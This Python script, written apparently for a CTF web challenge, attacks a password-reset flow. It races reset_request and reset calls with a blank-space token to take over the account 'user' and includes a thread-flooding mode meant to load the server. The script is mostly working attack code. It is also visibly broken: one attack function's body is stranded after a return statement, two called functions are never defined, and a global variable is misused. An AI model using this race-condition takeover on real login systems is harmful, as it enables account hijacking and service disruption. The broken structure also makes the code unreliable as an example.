import requests
import threading
import time
import random
from concurrent.futures import ThreadPoolExecutor, as_completed
import queue

# CTF 서버 URL
BASE_URL = "https://8aa65f309e2cb4964a3be1fe6e778c93.chall.wwctf.com"
TARGET_USERNAME = "user"
YOUR_TOKEN = "                 "  # 빈 문자열이 핵심!
NEW_PASSWORD = "hacked123"
headers = {'Content-Type': 'application/x-www-form-urlencoded'}

# 결과 저장용
result_queue = queue.Queue()

def reset_request_attack(delay=0):
    """향상된 reset_request 공격"""
    if delay > 0:
        time.sleep(delay)
    
    data = {'username': TARGET_USERNAME}
    try:
        start_time = time.time()
        response = requests.post(f"{BASE_URL}/reset_request", data=data, headers=headers, timeout=10)
        end_time = time.time()
        
        print(f"[RESET_REQUEST] Status: {response.status_code}, Time: {(end_time-start_time)*1000:.2f}ms")
        return response, end_time - start_time
    except Exception as e:
        print(f"[RESET_REQUEST] Error: {e}")
        return None, 0

def reset_attack(delay=0):
    """향상된 reset 공격"""
    if delay > 0:
        time.sleep(delay)
    
    data = {
        'token': YOUR_TOKEN,
        'new_password': NEW_PASSWORD
    }
    try:
        start_time = time.time()
        response = requests.post(f"{BASE_URL}/reset", data=data, headers=headers, timeout=10)
        end_time = time.time()
        
        success = "Password updated" in response.text
        print(f"[RESET] Status: {response.status_code}, Time: {(end_time-start_time)*1000:.2f}ms, Success: {success}")
        
        if success:
            result_queue.put(("SUCCESS", attempts))
        
        return success, end_time - start_time
    except Exception as e:
        print(f"[RESET] Error: {e}")
        return False, 0

def precise_race_attack():
    """정밀한 race condition 공격 - 빈 토큰 활용"""
    print("Starting precise race condition attack with empty token...")
    print(f"Target: {TARGET_USERNAME}")
    print(f"Empty Token Strategy")
    print(f"New Password: {NEW_PASSWORD}")
    print("-" * 60)
    
    success = False
    attempts = 0
    
    while not success and attempts < 100:
        attempts += 1
        print(f"\n=== Attempt {attempts} ===")
        
        # 동기화를 위한 이벤트
        reset_request_started = threading.Event()
        reset_triggered = threading.Event()
        
        def trigger_reset_request():
            try:
                print("[THREAD] Starting reset_request...")
                reset_request_started.set()
                response = requests.post(f"{BASE_URL}/reset_request", 
                                       data={'username': TARGET_USERNAME}, 
                                       headers=headers, timeout=10)
                print(f"[THREAD] reset_request completed: {response.status_code}")
                return response
            except Exception as e:
                print(f"[THREAD] reset_request error: {e}")
        
        def trigger_reset_with_timing():
            # reset_request가 시작될 때까지 대기
            reset_request_started.wait()
            
            # INSERT 후 UPDATE 전의 타이밍을 노림
            # 여러 다른 지연시간으로 시도
            delays = [0.001, 0.002, 0.005, 0.01, 0.02, 0.03]
            
            results = []
            for delay in delays:
                try:
                    time.sleep(delay)
                    print(f"[THREAD] Trying reset with {delay*1000:.1f}ms delay...")
                    
                    response = requests.post(f"{BASE_URL}/reset", 
                                           data={
                                               'token': YOUR_TOKEN,  # 빈 문자열
                                               'new_password': NEW_PASSWORD
                                           }, 
                                           headers=headers, timeout=5)
                    
                    success_result = "Password updated" in response.text
                    print(f"[THREAD] Reset attempt (delay {delay*1000:.1f}ms): {response.status_code}, Success: {success_result}")
                    results.append(success_result)
                    
                    if success_result:
                        return True
                        
                except Exception as e:
                    print(f"[THREAD] Reset error (delay {delay*1000:.1f}ms): {e}")
                    results.append(False)
            
            return any(results)
        
        # 두 스레드를 거의 동시에 시작
        with ThreadPoolExecutor(max_workers=2) as executor:
            reset_request_future = executor.submit(trigger_reset_request)
            reset_future = executor.submit(trigger_reset_with_timing)
            
            try:
                # reset 결과 확인
                success = reset_future.result(timeout=15)
                reset_request_future.result(timeout=15)  # 완료 대기
                
            except Exception as e:
                print(f"Exception in threads: {e}")
                success = False
        
        if success:
            break
        
        # 다음 시도 전 대기
        time.sleep(0.1 + random.uniform(0, 0.1))
    
    return success, attempts
    """적응형 race condition 공격"""
    print("Starting adaptive race condition attack...")
    print(f"Target: {TARGET_USERNAME}")
    print(f"Token: {YOUR_TOKEN}")
    print(f"New Password: {NEW_PASSWORD}")
    print("-" * 60)
    
    success = False
    attempts = 0
    timing_delays = [0.01, 0.02, 0.05, 0.08, 0.1, 0.15, 0.2]  # 다양한 타이밍 시도
    
    while not success and attempts < 200:
        attempts += 1
        print(f"\n=== Attempt {attempts} ===")
        
        # 랜덤한 타이밍 전략 선택
        strategy = random.choice(['burst', 'staggered', 'precise'])
        delay = random.choice(timing_delays)
        
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = []
            
            if strategy == 'burst':
                # 동시 폭발적 요청
                print(f"Strategy: BURST (delay: {delay}s)")
                
                # 여러 reset_request 동시 실행
                for i in range(5):
                    future = executor.submit(reset_request_attack, i * 0.001)
                    futures.append(('reset_request', future))
                
                # 짧은 지연 후 reset 공격
                time.sleep(delay)
                future = executor.submit(reset_attack, 0)
                futures.append(('reset', future))
                
            elif strategy == 'staggered':
                # 단계적 요청
                print(f"Strategy: STAGGERED (delay: {delay}s)")
                
                # reset_request 시작
                future = executor.submit(reset_request_attack, 0)
                futures.append(('reset_request', future))
                
                # 다양한 간격으로 reset 시도
                for i in range(3):
                    future = executor.submit(reset_attack, delay + i * 0.01)
                    futures.append(('reset', future))
                    
            else:  # precise
                # 정밀 타이밍
                print(f"Strategy: PRECISE (delay: {delay}s)")
                
                # reset_request와 거의 동시에 reset 실행
                future1 = executor.submit(reset_request_attack, 0)
                future2 = executor.submit(reset_attack, delay)
                futures.append(('reset_request', future1))
                futures.append(('reset', future2))
            
            # 결과 수집
            for request_type, future in futures:
                try:
                    if request_type == 'reset':
                        success_result, timing = future.result()
                        if success_result:
                            success = True
                            break
                    else:
                        future.result()
                except Exception as e:
                    print(f"Exception in {request_type}: {e}")
        
        if success:
            break
        
        # 적응적 대기 시간
        wait_time = min(0.1 + (attempts * 0.01), 1.0)
        time.sleep(wait_time)
    
    if success:
        print(f"\n🎉 Attack succeeded after {attempts} attempts!")
        print(f"Login credentials:")
        print(f"Username: {TARGET_USERNAME}")
        print(f"Password: {NEW_PASSWORD}")
    else:
        print(f"\n❌ Attack failed after {attempts} attempts")

def flooding_attack():
    """플러딩 기반 race condition 공격"""
    print("Starting flooding-based race condition attack...")
    print("-" * 60)
    
    success = False
    attempts = 0
    
    while not success and attempts < 50:
        attempts += 1
        print(f"\n=== Flooding Attempt {attempts} ===")
        
        with ThreadPoolExecutor(max_workers=20) as executor:
            # 대량의 reset_request로 서버 부하 생성
            reset_request_futures = []
            for i in range(10):
                future = executor.submit(reset_request_attack, i * 0.001)
                reset_request_futures.append(future)
            
            # 부하가 걸린 상태에서 reset 시도
            time.sleep(0.05)  # 부하 생성 시간
            
            reset_futures = []
            for i in range(5):
                future = executor.submit(reset_attack, i * 0.002)
                reset_futures.append(future)
            
            # reset 결과 확인
            for future in reset_futures:
                try:
                    success_result, _ = future.result()
                    if success_result:
                        success = True
                        break
                except:
                    continue
            
            # reset_request 완료 대기
            for future in reset_request_futures:
                try:
                    future.result()
                except:
                    continue
        
        if success:
            break
        
        time.sleep(0.2)
    
    return success, attempts

def benchmark_server_timing():
    """서버 응답 시간 벤치마크"""
    print("Benchmarking server response times...")
    print("-" * 40)
    
    reset_request_times = []
    reset_times = []
    
    # reset_request 벤치마크
    for i in range(10):
        _, timing = reset_request_attack()
        if timing > 0:
            reset_request_times.append(timing)
        time.sleep(0.1)
    
    # reset 벤치마크 (잘못된 토큰으로)
    original_token = YOUR_TOKEN
    YOUR_TOKEN = "INVALID_TOKEN"
    for i in range(10):
        _, timing = reset_attack()
        if timing > 0:
            reset_times.append(timing)
        time.sleep(0.1)
    YOUR_TOKEN = original_token
    
    if reset_request_times and reset_times:
        avg_reset_request = sum(reset_request_times) / len(reset_request_times)
        avg_reset = sum(reset_times) / len(reset_times)
        
        print(f"Average reset_request time: {avg_reset_request*1000:.2f}ms")
        print(f"Average reset time: {avg_reset*1000:.2f}ms")
        print(f"Suggested timing window: {avg_reset_request*1000/2:.2f}ms - {avg_reset_request*1000:.2f}ms")
        
        return avg_reset_request, avg_reset
    
    return None, None

if __name__ == "__main__":
    print("Enhanced CTF Race Condition Attack Tool")
    print("=" * 50)
    
    choice = input("""Choose attack method:
1. Precise race condition (recommended for empty token)
2. Burst empty token attack
3. Adaptive race condition (original)
4. Flooding attack  
5. Benchmark server timing
Choice (1-5): """)
    
    if choice == "1":
        success, attempts = precise_race_attack()
        if success:
            print(f"🎉 Precise attack succeeded after {attempts} attempts!")
            print(f"Username: {TARGET_USERNAME}")
            print(f"Password: {NEW_PASSWORD}")
        else:
            print(f"❌ Precise attack failed after {attempts} attempts")
    elif choice == "2":
        success, attempts = burst_empty_token_attack()
        if success:
            print(f"🎉 Burst attack succeeded after {attempts} attempts!")
        else:
            print(f"❌ Burst attack failed after {attempts} attempts")
    elif choice == "3":
        adaptive_race_condition_attack()
    elif choice == "4":
        success, attempts = flooding_attack()
        if success:
            print(f"🎉 Flooding attack succeeded after {attempts} attempts!")
        else:
            print(f"❌ Flooding attack failed after {attempts} attempts")
    elif choice == "5":
        benchmark_server_timing()
    else:
        print("Invalid choice")